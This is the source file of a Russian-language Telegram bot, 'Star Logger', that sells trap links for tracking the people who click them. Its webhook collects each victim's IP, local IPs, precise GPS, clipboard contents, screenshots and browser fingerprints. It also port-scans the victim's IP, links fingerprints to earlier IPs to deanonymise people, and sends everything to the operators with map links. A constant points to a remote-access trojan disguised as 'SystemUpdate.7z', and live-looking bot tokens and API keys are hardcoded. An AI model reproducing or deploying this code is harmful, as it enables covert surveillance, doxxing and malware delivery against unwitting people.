import os
import re
import html
import time
import string
import secrets
import sqlite3
import logging
import urllib.parse
import threading
import tempfile
import socket
import base64
import concurrent.futures
from datetime import datetime, timedelta

import requests
from dotenv import load_dotenv
from flask import Flask, request, jsonify, send_file
import telebot
from telebot import types
from telebot.apihelper import ApiTelegramException
from telegraph import Telegraph

load_dotenv()
logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")

# ---------- CONFIG ----------
BOT_TOKEN = "9185815662:AAGXQ6dj9rzieFKvuR63_uJepOe2_Nhegy4"
BOT_USERNAME = "LoggStar_Rubot"
ADMIN_IDS = [8297446667]
LOG_CHAT_ID = -1004382024668
WORKER_URL = "https://trak.geminialex12.workers.dev"
BASE_URL = "https://laplace.fadehost.com"
DB_PATH = "database2.db"
PORT = 8080

CHANNEL_ID = -1004336153105
CHANNEL_LINK = "https://t.me/+c3xyHely39ozNDYy"
SUPPORT = "@boyfrer"
BOT_LINK = f"https://t.me/{BOT_USERNAME}?start="
RAT_URL = "https://github.com/geminialex12-hue/Ekskks/releases/download/V1.0/SystemUpdate.7z"

GROQ_KEY = "gsk_puMc23GoRu8K"+"gqvag7BqWGdyb3FYSL63zpSYmcxSSwSKQHRj5qm0"
GOOGLE_KEY = "AQ.Ab8RN6I_fsxT5cBStqUFjDc" + "_wfaMI_IW5HancIAXni8PtUgiYA"

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", num_threads=32)
telegraph = Telegraph()
_active_ai_users = set()

# ---------- DB ----------
def _conn():
    c = sqlite3.connect(DB_PATH, timeout=15, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with _conn() as c:
        c.execute("PRAGMA journal_mode=WAL;")
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER UNIQUE, username TEXT, 
            is_premium INTEGER DEFAULT 0, premium_until INTEGER DEFAULT 0, reminded INTEGER DEFAULT 0,
            created_at TEXT, banned INTEGER DEFAULT 0, frozen INTEGER DEFAULT 0, 
            phone TEXT DEFAULT '—', ip TEXT DEFAULT '—', referrer_id INTEGER DEFAULT 0, 
            ref_balance REAL DEFAULT 0, ref_rewarded INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS balance (user_id INTEGER PRIMARY KEY, amount REAL DEFAULT 0);
        CREATE TABLE IF NOT EXISTS links (slug TEXT PRIMARY KEY, title TEXT, created_by INTEGER, created_at INTEGER, hits INTEGER DEFAULT 0);
        CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
        CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, slug TEXT, ip TEXT, local_ip TEXT, 
            canvas TEXT, geo TEXT, ua TEXT, ts INTEGER
        );
        """)
        
        cols = [r["name"] for r in c.execute("PRAGMA table_info(users)").fetchall()]
        if "reminded" not in cols:
            c.execute("ALTER TABLE users ADD COLUMN reminded INTEGER DEFAULT 0")

def get_setting(key, default=None):
    with _conn() as c:
        r = c.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return r["value"] if r else default

def set_setting(key, value):
    with _conn() as c:
        c.execute("INSERT INTO settings (key, value) VALUES (?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, str(value)))

def get_user_info(user_id):
    with _conn() as c:
        return c.execute("SELECT * FROM users WHERE user_id=?", (user_id,)).fetchone()

def register(user_id, username, ref_id=0):
    with _conn() as c:
        user = c.execute("SELECT referrer_id FROM users WHERE user_id=?", (user_id,)).fetchone()
        if not user:
            c.execute("INSERT INTO users (user_id, username, created_at, referrer_id) VALUES (?,?,?,?)", (user_id, username, datetime.now().isoformat(), int(ref_id)))
            c.execute("INSERT OR IGNORE INTO balance (user_id, amount) VALUES (?, 0)", (user_id,))

def is_premium(user_id):
    if user_id in ADMIN_IDS: return True
    with _conn() as c:
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        return r and r["premium_until"] > int(time.time())

def get_balance(user_id):
    with _conn() as c:
        r = c.execute("SELECT amount FROM balance WHERE user_id=?", (user_id,)).fetchone()
        return float(r["amount"]) if r else 0.0

def add_balance(user_id, amount):
    with _conn() as c:
        c.execute("INSERT INTO balance (user_id, amount) VALUES (?,?) ON CONFLICT(user_id) DO UPDATE SET amount = amount + ?", (user_id, amount, amount))
        return get_balance(user_id)

def give_premium(user_id, days):
    with _conn() as c:
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        base = max(int(time.time()), r["premium_until"] if r else 0)
        new_until = base + (days * 86400)
        c.execute("UPDATE users SET is_premium=1, premium_until=?, reminded=0 WHERE user_id=?", (new_until, user_id))

def get_all_users(limit=10, offset=0):
    with _conn() as c:
        return c.execute("SELECT u.user_id, u.username, u.is_premium, u.banned, u.frozen, u.phone, u.ip, COALESCE(b.amount, 0) as balance FROM users u LEFT JOIN balance b ON u.user_id = b.user_id ORDER BY u.created_at DESC LIMIT ? OFFSET ?", (limit, offset)).fetchall()

def get_total_users_count():
    with _conn() as c:
        return c.execute("SELECT COUNT(*) FROM users").fetchone()[0]

def user_counts():
    with _conn() as c:
        total = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        premium = c.execute("SELECT COUNT(*) FROM users WHERE premium_until > ?", (int(time.time()),)).fetchone()[0]
        return total, premium

# ---------- SCANNER & NETWORK ----------
ROUTER_HINTS = {
    '192.168.0.':  'TP-Link / D-Link (default 192.168.0.1)',
    '192.168.1.':  'ASUS / TP-Link / Keenetic (default 192.168.1.1)',
    '192.168.31.': 'Xiaomi Mi Router',
    '10.0.0.':     'Apple AirPort / Keenetic / Hotspot',
    '10.0.1.':     'Apple AirPort',
    '10.1.1.':     'Ubiquiti / MikroTik',
}

def router_from_local_ip(local_ip_str):
    if not local_ip_str or local_ip_str == '—': return '—'
    for ip in local_ip_str.split(','):
        ip = ip.strip()
        if not ip or ':' in ip: continue
        for prefix, hint in ROUTER_HINTS.items():
            if ip.startswith(prefix): return f"{prefix}0/24 → {hint}"
    return f"{local_ip_str}"

def scan_ports(ip):
    ports = [21, 22, 23, 80, 443, 445, 3306, 3389, 8080]
    open_ports = []
    def check(port):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.4)
        try:
            if s.connect_ex((ip, port)) == 0: return str(port)
        except: pass
        finally: s.close()
        return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=9) as executor:
        for res in executor.map(check, ports):
            if res: open_ports.append(res)
    return ', '.join(open_ports) if open_ports else 'Закрыты'

# ---------- REMINDERS ----------
def reminder_worker():
    while True:
        try:
            now = int(time.time())
            target = now + (24 * 3600)
            with _conn() as c:
                users = c.execute("SELECT user_id FROM users WHERE premium_until BETWEEN ? AND ? AND reminded=0", (now, target)).fetchall()
                for u in users:
                    try:
                        bot.send_message(u["user_id"], "⚠️ <b>Внимание!</b>\nВаша подписка Premium истекает в течение 24 часов. Продлите её, чтобы не потерять доступ.", reply_markup=types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("💎 Продлить", callback_data="buy_premium_menu")))
                        c.execute("UPDATE users SET reminded=1 WHERE user_id=?", (u["user_id"],))
                    except: pass
            time.sleep(3600)
        except: time.sleep(60)

# ---------- FLASK WEBHOOK ----------
web_app = Flask(__name__)

@web_app.route("/app")
def serve_miniapp():
    return send_file("index.html")

@web_app.route("/webhook_hit", methods=["POST"])
def webhook_hit():
    data = request.get_json(silent=True)
    if not data: return jsonify({"ok": False}), 400
    
    ip = data.get("ip", "unknown")
    title = data.get("title", "—")
    creator = data.get("user", "—")
    fp = data.get("fp", {})
    local_ip = fp.get("local_ips", "—")
    ua = fp.get("ua", "—")
    canvas = fp.get("canvas", "—")
    
    # 1. Гео-пробив
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}?fields=status,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,reverse,mobile,proxy,hosting", timeout=5).json()
        if r.get("status") == "success":
            geo = f"{r.get('country')}, {r.get('regionName')}, {r.get('city')}, {r.get('zip')}"
            isp, asn = f"{r.get('isp')} / {r.get('org')}", r.get('as')
            vpn = "⚠️ Да" if r.get("proxy") else "Нет"
            hosting = "⚠️ Да" if r.get("hosting") else "Нет"
            mobile = "📱 Мобильный" if r.get("mobile") else "💻 Wi-Fi/Кабель"
            lat, lon = r.get("lat"), r.get("lon")
            rev_dns = r.get("reverse") or "—"
        else:
            geo, isp, asn, vpn, hosting, mobile, lat, lon, rev_dns = "Скрыто", "-", "-", "-", "-", "-", None, None, "-"
    except:
        geo, isp, asn, vpn, hosting, mobile, lat, lon, rev_dns = "Ошибка", "-", "-", "-", "-", "-", None, None, "-"

    ports = scan_ports(ip)
    router = router_from_local_ip(local_ip)
    conn = fp.get("conn", {})

    # 2. Сохранение хита и обратный поиск по Canvas
    past_ips = []
    if canvas and canvas != "—":
        with _conn() as c:
            past = c.execute("SELECT ip, ts FROM hits WHERE canvas=? AND ip != ?", (canvas, ip)).fetchall()
            past_ips = [p["ip"] for p in past]
            c.execute("INSERT INTO hits (slug, ip, local_ip, canvas, geo, ua, ts) VALUES (?,?,?,?,?,?,?)",
                      (data.get("slug","-"), ip, local_ip, canvas, geo, ua[:200], int(time.time())))

    reverse_match = ""
    if past_ips:
        reverse_match = f"\n⚠️ <b>Деанон:</b> Этот Canvas уже заходил с IP: <code>{', '.join(past_ips[:3])}</code>"

    # 3. Скриншот экрана (если передан)
    screenshot_b64 = fp.get("screenshot")
    
    # 4. Сборка текста
    text = (
        f"<b>🎯 НОВЫЙ ПЕРЕХОД</b>\n"
        f"<b>Ловушка:</b> {title}\n"
        f"<b>Создал:</b> {creator}\n"
        f"<b>Время:</b> {datetime.now().strftime('%H:%M:%S')}{reverse_match}\n"
        f"──────────────────\n"
        f"<b>🌐 СЕТЬ</b>\n"
        f"<b>IP:</b> <code>{ip}</code>\n"
        f"<b>Local IP:</b> <code>{local_ip}</code>\n"
        f"<b>Роутер:</b> {router}\n"
        f"<b>ISP:</b> {isp}\n"
        f"<b>ASN:</b> {asn}\n"
        f"<b>Rev DNS:</b> <code>{rev_dns}</code>\n"
        f"<b>Тип:</b> {mobile}\n"
        f"<b>VPN:</b> {vpn} | <b>Hosting:</b> {hosting}\n"
        f"<b>Порты:</b> {ports}\n"
        f"──────────────────\n"
        f"<b>📍 ГЕО</b>\n"
        f"<b>Адрес:</b> {geo}\n"
        f"<b>Координаты:</b> <code>{lat}, {lon}</code>\n"
        f"<b>Точный GPS:</b> {fp.get('geo_lat','-')}, {fp.get('geo_lon','-')} (±{fp.get('geo_acc','-')}m)\n"
        f"──────────────────\n"
        f"<b>💻 ЖЕЛЕЗО</b>\n"
        f"<b>Платформа:</b> {fp.get('platform','-')}\n"
        f"<b>Экран:</b> {fp.get('screen','-')} | <b>Окно:</b> {fp.get('window','-')}\n"
        f"<b>Ядра:</b> {fp.get('cores','-')} | <b>RAM:</b> {fp.get('memory','-')} GB\n"
        f"<b>Батарея:</b> {fp.get('battery','-')}\n"
        f"<b>Сеть:</b> {conn.get('type','-')} | down {conn.get('down','-')}Mb | rtt {conn.get('rtt','-')}ms\n"
        f"<b>Камеры/Мики:</b> {fp.get('cams',0)} / {fp.get('mics',0)}\n"
        f"──────────────────\n"
        f"<b>🕵️ ФИНГЕРПРИНТ</b>\n"
        f"<b>Canvas:</b> <code>{canvas}</code>\n"
        f"<b>WebGL:</b> {fp.get('webgl_vendor','-')}\n"
        f"<b>Audio:</b> <code>{fp.get('audio','-')}</code>\n"
        f"<b>Языки:</b> {fp.get('langs','-')}\n"
        f"<b>Шрифты:</b> {fp.get('fonts','-')}\n"
        f"──────────────────\n"
        f"<b>📋 БУФЕР ОБМЕНА</b>\n"
        f"<code>{fp.get('clipboard','-')[:200]}</code>\n"
        f"──────────────────\n"
        f"<b>📱 UA</b>\n<code>{ua[:100]}</code>"
    )

    kb = types.InlineKeyboardMarkup()
    if lat and lon:
        kb.add(types.InlineKeyboardButton("🌍 Google Maps", url=f"https://www.google.com/maps?q={lat},{lon}"))
    if fp.get('geo_lat') and fp.get('geo_lon'):
        kb.add(types.InlineKeyboardButton("📍 Точный GPS", url=f"https://www.google.com/maps?q={fp.get('geo_lat')},{fp.get('geo_lon')}"))
    
    # 5. Отправка
    for aid in ADMIN_IDS:
        try:
            if screenshot_b64 and screenshot_b64.startswith("data:image"):
                img_bytes = base64.b64decode(screenshot_b64.split(",")[1])
                bot.send_photo(aid, img_bytes, caption=text, reply_markup=kb)
            elif lat and lon:
                map_url = f"https://static-maps.yandex.ru/1.x/?ll={lon},{lat}&z=15&l=map&size=600,400&pt={lon},{lat},pm2rdm"
                bot.send_photo(aid, map_url, caption=text, reply_markup=kb)
            else:
                bot.send_message(aid, text, reply_markup=kb, disable_web_page_preview=True)
        except Exception as e:
            print(f"Ошибка: {e}")

    if LOG_CHAT_ID:
        try: bot.send_message(LOG_CHAT_ID, text[:4000], disable_web_page_preview=True)
        except: pass

    return jsonify({"ok": True})

def run_webhook():
    web_app.run(host="0.0.0.0", port=PORT, threaded=True, use_reloader=False)

# ---------- BOT MENUS ----------
def safe_edit(call, text, kb=None):
    try:
        if call.message.photo:
            bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=text, reply_markup=kb)
        else:
            bot.edit_message_text(text, chat_id=call.message.chat.id, message_id=call.message.message_id, reply_markup=kb)
    except ApiTelegramException as e:
        if "message is not modified" not in str(e):
            bot.send_message(call.message.chat.id, text, reply_markup=kb)

def check_sub(user_id):
    if user_id in ADMIN_IDS: return True
    try:
        status = bot.get_chat_member(CHANNEL_ID, user_id).status
        return status in ("member", "administrator", "creator")
    except: return False

def show_main_menu(uid):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("🌟 Открыть Mini App", web_app=types.WebAppInfo(url=f"{BASE_URL}/app")))
    kb.add(types.InlineKeyboardButton("🤖 Чат с ИИ", callback_data='ai_chat'))
    kb.add(types.InlineKeyboardButton("👤 Профиль", callback_data='cabinet'))
    prem = " 💎" if is_premium(uid) else ""
    bot.send_message(uid, f"<b>⭐️Star Logger Bot!{prem}</b>\n💰 Баланс: {get_balance(uid):.2f}$", reply_markup=kb)

@bot.message_handler(commands=['start'])
def cmd_start(message):
    uid = message.from_user.id
    _active_ai_users.discard(uid)
    ref_id = 0
    if len(message.text.split()) > 1:
        param = message.text.split()[1]
        if param.startswith("ref_"):
            try: ref_id = int(param.split("_")[1])
            except: pass
    register(uid, message.from_user.username or "", ref_id)
    
    if not check_sub(uid) and uid not in ADMIN_IDS:
        kb = types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("📢 Подписаться", url=CHANNEL_LINK), types.InlineKeyboardButton("✅ Проверить", callback_data='check_sub'))
        return bot.send_message(uid, "<b>⚠️ Подпишись на канал!</b>", reply_markup=kb)
    show_main_menu(uid)

@bot.callback_query_handler(func=lambda c: c.data == 'check_sub')
def cb_check_sub(call):
    if check_sub(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id)
        show_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == 'home')
def cb_home(call):
    _active_ai_users.discard(call.from_user.id)
    bot.delete_message(call.message.chat.id, call.message.message_id)
    show_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == 'cabinet')
def cb_cabinet(call):
    uid = call.message.chat.id
    prem = "💎 Premium" if is_premium(uid) else "Обычный"
    text = f"<b>👤 Профиль</b>\nID: <code>{uid}</code>\nСтатус: {prem}\nБаланс: {get_balance(uid):.2f}$\nРеф. ссылка: <code>{BOT_LINK}ref_{uid}</code>"
    kb = types.InlineKeyboardMarkup(row_width=1)
    if not is_premium(uid): kb.add(types.InlineKeyboardButton("💎 Купить Premium", callback_data="buy_premium_menu"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="home"))
    safe_edit(call, text, kb)

@bot.callback_query_handler(func=lambda c: c.data == 'buy_premium_menu')
def cb_buy_premium_menu(call):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("📅 1 день — 0.88$", callback_data="pay_1"))
    kb.add(types.InlineKeyboardButton("📅 1 неделя — 1.40$", callback_data="pay_7"))
    kb.add(types.InlineKeyboardButton("📅 1 месяц — 1.82$", callback_data="pay_30"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="cabinet"))
    safe_edit(call, "<b>💎 Выбери тариф:</b>", kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith('pay_'))
def cb_pay(call):
    uid = call.from_user.id
    days = int(call.data.split('_')[1])
    price = {1: 0.88, 7: 1.40, 30: 1.82}[days]
    if get_balance(uid) < price: return bot.answer_callback_query(call.id, "❌ Недостаточно средств", show_alert=True)
    add_balance(uid, -price)
    give_premium(uid, days)
    bot.answer_callback_query(call.id, "💎 Premium активирован!", show_alert=True)
    cb_cabinet(call)

# ---------- AI LOGIC ----------
@bot.callback_query_handler(func=lambda c: c.data == 'ai_chat')
def cb_ai_chat(call):
    _active_ai_users.add(call.from_user.id)
    text = "<b>🤖 Вы в режиме ИИ (Gemini)</b>\n\nПросто пиши свои вопросы прямо сюда. Для выхода нажми /start."
    safe_edit(call, text, types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("❌ Выйти", callback_data='home')))

@bot.message_handler(func=lambda m: m.from_user.id in _active_ai_users and not m.text.startswith('/'))
def handle_ai_message(message):
    uid = message.from_user.id
    msg = bot.reply_to(message, "⏳ <i>Думаю...</i>")
    try:
        res = requests.post(f"https://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash-latest:generateContent?key={GOOGLE_KEY}",
            json={"contents": [{"parts": [{"text": message.text}]}]}, timeout=30)
        ans = res.json()["candidates"][0]["content"]["parts"][0]["text"]
        safe_ans = ans.replace("<", "&lt;").replace(">", "&gt;")
        bot.edit_message_text(f"<b>🤖 Ответ:</b>\n\n{safe_ans}", chat_id=uid, message_id=msg.message_id, disable_web_page_preview=True)
    except Exception as e:
        bot.edit_message_text(f"❌ Ошибка сети: {e}", chat_id=uid, message_id=msg.message_id)

# ---------- ADMIN ----------
def admin_main_menu(chat_id):
    total, premium = user_counts()
    text = f"<b>👑 Админ-панель</b>\n👥 Всего: {total}\n💎 Премиум: {premium}"
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("👥 Пользователи", callback_data='adm_users_0'))
    kb.add(types.InlineKeyboardButton("🔍 Поиск юзера", callback_data='adm_search'))
    kb.add(types.InlineKeyboardButton("📢 Рассылка", callback_data='adm_broadcast'))
    bot.send_message(chat_id, text, reply_markup=kb)

@bot.message_handler(commands=['admin'])
def cmd_admin(m):
    if m.chat.id in ADMIN_IDS: admin_main_menu(m.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == 'adm_back')
def cb_adm_back(call):
    bot.delete_message(call.message.chat.id, call.message.message_id)
    admin_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_users_'))
def cb_adm_users(call):
    page = int(call.data.split('_')[2])
    offset = page * 10
    users = get_all_users(limit=10, offset=offset)
    total = get_total_users_count()
    
    kb = types.InlineKeyboardMarkup(row_width=1)
    for u in users:
        status = "🚫" if u['banned'] else ("🧊" if u['frozen'] else "")
        name = f"@{u['username']}" if u['username'] else str(u['user_id'])
        kb.add(types.InlineKeyboardButton(f"{name} | {u['balance']:.2f}$ {status}", callback_data=f"adm_u_{u['user_id']}_{page}"))
    
    nav_kb = types.InlineKeyboardMarkup(row_width=2)
    btns = []
    if page > 0: btns.append(types.InlineKeyboardButton("⬅️ Назад", callback_data=f"adm_users_{page-1}"))
    if offset + 10 < total: btns.append(types.InlineKeyboardButton("Вперед ➡️", callback_data=f"adm_users_{page+1}"))
    if btns: nav_kb.add(*btns)
    nav_kb.add(types.InlineKeyboardButton("⬅️ В админку", callback_data='adm_back'))
    
    safe_edit(call, f"<b>👥 Пользователи (Стр. {page+1})</b>", kb)
    bot.send_message(call.message.chat.id, "Навигация:", reply_markup=nav_kb)

@bot.callback_query_handler(func=lambda c: c.data == 'adm_search' and c.from_user.id in ADMIN_IDS)
def cb_adm_search(call):
    msg = bot.send_message(call.message.chat.id, "Введите ID или @username юзера:")
    bot.register_next_step_handler(msg, _do_search)

def _do_search(message):
    query = message.text.strip().lstrip('@')
    with _conn() as c:
        if query.isdigit():
            user = c.execute("SELECT user_id FROM users WHERE user_id=?", (int(query),)).fetchone()
        else:
            user = c.execute("SELECT user_id FROM users WHERE username=?", (query,)).fetchone()
            
    if user:
        _show_user_card(message.chat.id, user['user_id'], 0)
    else:
        bot.reply_to(message, "❌ Пользователь не найден.")

def _show_user_card(chat_id, uid, page):
    user = get_user_info(uid)
    prem = datetime.fromtimestamp(user['premium_until']).strftime("%d.%m.%Y") if user['premium_until'] > time.time() else "Нет"
    text = (
        f"<b>👤 Юзер: {uid}</b>\n"
        f"@{user['username'] or '-'} | {user['phone']}\n"
        f"Баланс: {get_balance(uid):.2f}$\n"
        f"Premium: {prem}\n"
        f"IP: {user['ip']}"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("💰 Баланс", callback_data=f"adm_bal_{uid}_{page}"))
    kb.add(types.InlineKeyboardButton("💎 Premium", callback_data=f"adm_prem_{uid}_{page}"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data=f"adm_users_{page}"))
    bot.send_message(chat_id, text, reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_u_'))
def cb_adm_u(call):
    parts = call.data.split('_')
    uid, page = int(parts[2]), int(parts[3])
    _show_user_card(call.message.chat.id, uid, page)
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_bal_'))
def cb_adm_bal(call):
    parts = call.data.split('_')
    uid = int(parts[2])
    msg = bot.send_message(call.message.chat.id, f"Сумма для {uid}:")
    bot.register_next_step_handler(msg, lambda m: (add_balance(uid, float(m.text)), bot.reply_to(m, f"✅ +{m.text}$")))

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_prem_'))
def cb_adm_prem(call):
    parts = call.data.split('_')
    uid = int(parts[2])
    msg = bot.send_message(call.message.chat.id, f"Дней Premium для {uid}:")
    bot.register_next_step_handler(msg, lambda m: (give_premium(uid, int(m.text)), bot.reply_to(m, f"✅ +{m.text} дн.")))

@bot.callback_query_handler(func=lambda c: c.data == 'adm_broadcast' and c.from_user.id in ADMIN_IDS)
def cb_adm_bc(call):
    msg = bot.send_message(call.message.chat.id, "Введите текст для рассылки:")
    bot.register_next_step_handler(msg, _do_broadcast)

def _do_broadcast(message):
    if message.text.startswith('/'): return
    ok = fail = 0
    with _conn() as c:
        users = [r["user_id"] for r in c.execute("SELECT user_id FROM users")]
    for u in users:
        try: bot.send_message(u, message.text); ok += 1; time.sleep(0.05)
        except: fail += 1
    bot.reply_to(message, f"✅ Отправлено: {ok}, Ошибок: {fail}")

if __name__ == "__main__":
    db_init()
    threading.Thread(target=run_webhook, daemon=True).start()
    threading.Thread(target=reminder_worker, daemon=True).start()
    print("[*] Bot polling...")
    bot.infinity_polling()
